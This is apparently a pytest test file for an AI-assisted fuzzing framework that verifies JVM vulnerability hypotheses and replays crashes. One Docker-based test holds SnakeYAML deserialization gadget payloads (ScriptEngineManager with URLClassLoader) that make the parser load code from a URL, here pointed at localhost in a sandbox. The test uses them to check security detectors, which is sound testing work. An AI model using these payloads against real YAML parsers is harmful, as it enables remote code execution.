import hashlib
import json
import os
import subprocess
import time
from threading import Event
from types import SimpleNamespace
from pathlib import Path

import pytest

from fbv3.jvm.evidence import digest, fault, save
from fbv3.jvm.poc_evidence import PROBE_FORMAT, checked_probe


def probe(root, cfg, vid, session_id, kind="java.lang.ClassCastException", expected=""):
    root.mkdir(parents=True)
    (root / "input").write_bytes((kind + session_id).encode())
    output = f"== Java Exception: {kind}: observed\n\tat library.Parser.parse(Parser.java:20)\n"
    (root / "execution.log").write_text(output)
    value = {"format": PROBE_FORMAT, "vh_id": vid, "session_id": session_id, "role": "poc",
             "expected_signature": expected, "runtime_sha256": cfg["runtime_sha256"], "image": cfg["image"],
             "input_sha256": digest(root / "input"), "log_sha256": digest(root / "execution.log"),
             "execution_complete": True, "exit_code": 77, "fault": fault(output, cfg["recipe"]["target_class"])}
    save(root / "witness.json", value)
    return root / "witness.json", value


def test_probe_match_requires_intended_fault_and_intact_session_evidence(tmp_path):
    cfg = {"recipe": {"target_class": "fuzz.Target"}, "runtime_sha256": "a" * 64, "image": "sha256:image"}
    path, value = probe(tmp_path / "probe", cfg, "b" * 12, "c" * 32)
    assert checked_probe(path, cfg) is None
    expected = value["fault"]["signature_short"]
    assert checked_probe(path, cfg, session_id="c" * 32, expected_signature=expected) == value
    assert checked_probe(path, cfg, session_id="d" * 32, expected_signature=expected) is None
    assert checked_probe(path, {**cfg, "image": "different"}, expected_signature=expected) is None
    (path.parent / "execution.log").write_text("changed\n")
    assert checked_probe(path, cfg, expected_signature=expected) is None


def test_old_verifier_fault_cannot_cancel_poc_repair_attempts(tmp_path):
    from fbv3.config import Task
    from fbv3.jvm.runner import Campaign
    from fbv3.store import Store
    task = Task.from_dict({"name": "test", "project": "test", "language": "jvm", "stages": [],
                           "directed": {"max_poc_attempts": 3}})
    cfg = {"campaign": str(tmp_path / "campaign"), "recipe": {"target_class": "fuzz.Target"},
           "runtime_sha256": "a" * 64, "image": "sha256:image"}
    subject = Campaign.__new__(Campaign)
    subject.task, subject.jvm_ctx = task, {"jvm": cfg}
    subject.pool, subject.store = SimpleNamespace(stopped=Event()), Store(tmp_path)
    try:
        subject.store.start_run("test", task.to_dict())
        vid = subject.store.create_vh("jvm", function_name="library.Parser.parse", finder_score=.9)
        calls = []
        def session(role, prompt, tools, name, **kwargs):
            calls.append(role)
            sid = f"{len(calls):032x}"
            out = tmp_path / "sessions" / sid / "out"
            out.mkdir(parents=True)
            save(out.parent / "ctx.json", {"session_id": sid})
            if role == "verifier":
                probe(tmp_path / "campaign/probes/old", cfg, vid, sid)
                save(out / "verdict.json", {"score": .9, "poc_signature": ""})
            else:
                kind = ("java.lang.ClassCastException" if calls.count("poc") == 1
                        else "com.code_intelligence.jazzer.api.FuzzerSecurityIssueHigh")
                probe(tmp_path / "campaign/probes" / sid, cfg, vid, sid, kind)
                save(out / "report.json", {"observed": kind})
            return out
        subject.session = session
        subject.verify_hypothesis(vid, {"finder_score": .9}, {}, time.monotonic() + 300)
        assert calls == ["verifier", "poc", "poc"]
        receipts = [json.loads(p.read_text()) for p in (tmp_path / "campaign/poc-attempts" / vid).glob("*.json")]
        assert sum(bool(value["matching_probes"]) for value in receipts) == 1
        assert subject.store.get_vh(vid)["status"] == "poc_failed"
    finally:
        subject.store.close()


def test_short_remaining_budget_preserves_pending_jvm_hypothesis(tmp_path, monkeypatch):
    from fbv3.config import Task
    from fbv3.jvm import runner
    from fbv3.store import Store
    task = Task.from_dict({"name": "test", "project": "test", "language": "jvm", "stages": []})
    subject = runner.Campaign.__new__(runner.Campaign)
    subject.task, subject.pool = task, SimpleNamespace(stopped=Event())
    subject.jvm_ctx = {"jvm": {"campaign": str(tmp_path / "campaign"), "runtime_sha256": "a" * 64}}
    subject.store = Store(tmp_path)
    now, calls = [100.0], []
    monkeypatch.setattr(runner.time, "monotonic", lambda: now[0])
    def session(role, prompt, tools, name, **kwargs):
        calls.append(role)
        assert kwargs["min_runtime"] == 40 and role == "verifier"
        out = tmp_path / "verifier/out"
        out.mkdir(parents=True)
        save(out / "verdict.json", {"score": .9, "poc_signature": ""})
        now[0] = 135.0
        return out
    subject.session = session
    try:
        subject.store.start_run("test", task.to_dict())
        vid = subject.store.create_vh("jvm", function_name="library.Parser.parse", finder_score=.9)
        subject.verify_hypothesis(vid, {"finder_score": .9}, {}, 124.0)
        assert not calls and subject.store.get_vh(vid)["status"] == "pending_verify"
        subject.verify_hypothesis(vid, {"finder_score": .9}, {}, 159.0)
        assert calls == ["verifier"] and subject.store.get_vh(vid)["status"] == "pending_poc"
        assert json.loads((tmp_path / "campaign/hypotheses" / vid / "verification.json").read_text())["verdict"]["score"] == .9
    finally:
        subject.store.close()


def test_stable_replay_registers_unrelated_crash_without_promoting_hypothesis(tmp_path):
    from fbv3.jvm.replay import replay
    from fbv3.store import Store
    recipe = {"target_class": "fuzz.Target"}
    runtime = {"recipe": recipe, "image": "sha256:image"}
    cfg = {**runtime, "runtime_sha256": hashlib.sha256(json.dumps(runtime, sort_keys=True).encode()).hexdigest()}
    save(tmp_path / "lg/jvm/jvm-runtime.json", runtime)
    campaign = tmp_path / "campaign"
    (campaign / "crashes").mkdir(parents=True)
    store = Store(tmp_path)
    try:
        store.start_run("test", {})
        vid = store.create_vh("jvm", function_name="library.Parser.parse", finder_score=.9)
        path, value = probe(campaign / "probes/ordinary", cfg, vid, "a" * 32)
        (campaign / "crashes/crash-input").write_bytes((path.parent / "input").read_bytes())
        def execute(args, name, timeout):
            output = (path.parent / "execution.log").read_bytes()
            (campaign / name).write_bytes(output)
            return subprocess.CompletedProcess(args, 77, output, b"")
        replay(tmp_path, campaign, recipe, store, execute, attempts=2, timeout_s=5)
        assert len(store.crashes()) == 1 and not store.crashes()[0]["vh_id"]
        assert store.get_vh(vid)["status"] == "pending_verify"
        save(campaign / "hypotheses" / vid / "verification.json", {"vh_id": vid,
             "runtime_sha256": cfg["runtime_sha256"], "poc_signature": value["fault"]["signature_short"]})
        replay(tmp_path, campaign, recipe, store, execute, attempts=2, timeout_s=5)
        assert store.get_vh(vid)["status"] == "poc_generated"
        store.move_vh(vid, "rejected", reason="later independent review")
        replay(tmp_path, campaign, recipe, store, execute, attempts=2, timeout_s=5, retry_all=False)
        assert store.get_vh(vid)["status"] == "rejected"
    finally:
        store.close()


@pytest.mark.docker
def test_real_snakeyaml_wrong_constructor_and_security_signal_stay_distinct(tmp_path):
    from fbv3.jvm.probe import execute as execute_probe
    from fbv3.jvm.replay import replay
    from fbv3.sandbox import docker
    from fbv3.store import Store
    location = os.environ.get("FBV3_TEST_JVM_POC_SNAKEYAML_RUN")
    if not location:
        pytest.skip("set an unchanged completed SnakeYAML 1.33 regression run")
    prior = Path(location).resolve()
    outcome = json.loads((prior / "result.json").read_text())
    assert outcome["source"]["source_commit"] == "7f5106920d7754ecab734725ba577083e55c7204"
    assert outcome["source"]["source_dirty"] is False
    runtime = json.loads((prior / "lg/jvm/jvm-runtime.json").read_text())
    root = tmp_path / "run"
    campaign = root / "shared/fuzz/jvm/1"
    for name in ("crashes", "corpus"):
        (campaign / name).mkdir(parents=True)
    save(root / "lg/jvm/jvm-runtime.json", runtime)
    cfg = {"recipe": runtime["recipe"], "image": runtime["image"], "runtime_files": runtime["files"],
           "build_out": str(prior / "lg/jvm/out/address"), "source": str(prior / "source"),
           "campaign": str(campaign), "memory_mb": 1024, "cpus": 1,
           "runtime_sha256": hashlib.sha256(json.dumps(runtime, sort_keys=True).encode()).hexdigest()}
    store = Store(root)
    try:
        store.start_run("real-snakeyaml-poc", {})
        vid = store.create_vh("jvm", function_name="org.yaml.snakeyaml.Yaml.load", finder_score=.9)
        ctx = {"ws_root": str(root / "shared"), "jvm": cfg, "vh_id": vid, "role": "poc", "session_id": "a" * 32}
        inputs = {
            "wrong-constructor": b'!!javax.script.ScriptEngineManager [!!java.net.URL ["http://127.0.0.1:9/x"]]\n',
            "actual-loader": b'!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://127.0.0.1:18080/fbv3-snakeyaml/"]]]]\n'}
        observations = {}
        for name, data in inputs.items():
            path = tmp_path / name
            path.write_bytes(data)
            observations[name] = execute_probe(ctx, path, 120)
            assert observations[name]["detectors"]["runtime_sha256"] == cfg["runtime_sha256"]
            assert observations[name]["detectors"]["log_sha256"] == observations[name]["log_sha256"]
            assert {"ReflectiveCall", "ServerSideRequestForgery"} <= set(observations[name]["detectors"]["security_detectors"])
            witness = root / "shared" / observations[name]["witness"].removeprefix("/ws/")
            assert bool(checked_probe(witness, cfg, vh_id=vid, session_id=ctx["session_id"])) == (name == "actual-loader")
        assert observations["wrong-constructor"]["fault"]["class"] == "java.lang.ClassCastException"
        assert observations["actual-loader"]["fault"]["class"] == "com.code_intelligence.jazzer.api.FuzzerSecurityIssueMedium"
        def execute(args, name, timeout):
            result = docker.run_container(["docker", "run", "--rm", "--network", "none", "--user", docker.uid_gid(),
                "-e", "HOME=/tmp", "--entrypoint", "/out/fbv3-jvm", *docker.resource_args(1024, 1, 128),
                *docker.bind_mount(Path(cfg["build_out"]), "/out", "ro"), *docker.bind_mount(campaign, "/campaign"),
                cfg["image"], *args], timeout=timeout)
            (campaign / name).write_bytes(result.stdout + result.stderr)
            return result
        result = replay(root, campaign, cfg["recipe"], store, execute, attempts=2, timeout_s=60)
        assert result["replayed"] == 2 and result["pending"] == 0
        crashes = {row["crash_class"]: row for row in store.crashes()}
        assert not crashes["java.lang.ClassCastException"]["vh_id"]
        assert crashes["com.code_intelligence.jazzer.api.FuzzerSecurityIssueMedium"]["vh_id"] == vid
        assert store.get_vh(vid)["status"] == "poc_generated"
        save(tmp_path / "result.json", {"source": outcome["source"], "runtime_sha256": cfg["runtime_sha256"],
            "observations": observations, "replay": result, "hypothesis": store.get_vh(vid)})
    finally:
        store.close()
